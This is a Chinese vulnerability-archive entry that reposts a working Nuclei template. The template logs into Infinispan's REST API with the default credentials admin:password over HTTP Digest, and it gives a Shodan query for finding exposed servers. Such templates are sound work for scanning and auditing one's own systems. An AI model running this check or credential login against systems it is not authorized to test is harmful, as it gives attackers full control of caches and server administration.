---
title: 'infinispan-default-login: Infinispan - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: redhat
product: Infinispan
published: '2026-05-14'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/infinispan/infinispan-default-login.yaml
biupoc_url: https://poc.biu.life/ti/MJRoQfAGYsmY1MgQsZ2SriWIbo5u8KrK3pGpEgQ-43QkvBqy_Hh6goUkP0nz_2cniBfuyiwYvkQBNCeHNaCWgAU65eI
references:
- https://projectdiscovery.io/nuclei
- https://github.com/projectdiscovery/nuclei-templates
- https://infinispan.org/get-started/
- https://infinispan.org/docs/stable/titles/cli/cli.html
- https://infinispan.org/blog/2020/06/04/server-secure-by-default
- https://github.com/projectdiscovery/nuclei-templates/actions
- https://infinispan.org/docs/stable/titles/server/server.html
- https://infinispan.org/docs/stable/titles/security/security.html
---

# infinispan-default-login: Infinispan - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MJRoQfAGYsmY1MgQsZ2SriWIbo5u8KrK3pGpEgQ-43QkvBqy_Hh6goUkP0nz_2cniBfuyiwYvkQBNCeHNaCWgAU65eI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Infinispan
- **收录日期**：2026-05-14
- **PoC 状态**：Public

## 描述

The Infinispan REST API was found exposed with the default administrator credentials `admin:password`. An unauthenticated network attacker can authenticate via HTTP Digest and gain full read/write access to all cache managers, caches, and server administration endpoints.

## PoC

```yaml
id: infinispan-default-login

info:
  name: Infinispan - Default Admin Login
  author: DhiyanesDk
  severity: high
  description: |
    The Infinispan REST API was found exposed with the default administrator credentials `admin:password`. An unauthenticated network attacker can authenticate via HTTP Digest and gain full read/write access to all cache managers, caches, and server administration endpoints.
  reference:
    - https://infinispan.org/docs/stable/titles/security/security.html
    - https://infinispan.org/
  metadata:
    max-request: 2
    verified: true
    vendor: redhat
    product: infinispan
    shodan-query: http.favicon.hash:647951307
  tags: default-login,infinispan,redhat,config

flow: http(1) && http(2)

variables:
  username: "admin"
  password: "password"

http:
  - raw:
      - |
        GET /rest/v2/cache-managers/default HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json

    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 401'
          - 'contains(tolower(header_1), "digest realm=")'
        condition: and
        internal: true

    extractors:
      - type: regex
        name: realm
        part: header
        group: 1
        regex:
          - 'realm="([^"]+)"'
        internal: true

      - type: regex
        name: nonce
        part: header
        group: 1
        regex:
          - 'nonce="([^"]+)"'
        internal: true

  - raw:
      - |
        GET /rest/v2/cache-managers/default HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json
        Authorization: Digest username="{{username}}", realm="{{realm}}", nonce="{{nonce}}", uri="/rest/v2/cache-managers/default", qop=auth, nc=00000001, cnonce="0a4f113b", response="{{md5(concat(md5(concat(username,":",realm,":",password)),":",nonce,":00000001:0a4f113b:auth:",md5("GET:/rest/v2/cache-managers/default")))}}", algorithm=MD5

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "\"name\"", "\"cache_manager_status\"")'
        condition: and
# digest: 4b0a00483046022100afa7f6ccdbb8f26f5da99d449c9ee0cdc0e5246a464961bcd6e29d60affa621c022100984d6b7cb6800f661ec1e5334810ded837a213e8687063e76858a7e5ffc1e019:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_infinispan-default-login-infinispan-default-admin-login.yaml`](../../pocs/2026/2026_infinispan-default-login-infinispan-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/infinispan/infinispan-default-login.yaml
- https://projectdiscovery.io/nuclei
- https://github.com/projectdiscovery/nuclei-templates
- https://infinispan.org/get-started/
- https://infinispan.org/docs/stable/titles/cli/cli.html
- https://infinispan.org/blog/2020/06/04/server-secure-by-default
- https://github.com/projectdiscovery/nuclei-templates/actions
- https://infinispan.org/docs/stable/titles/server/server.html
- https://infinispan.org/docs/stable/titles/security/security.html
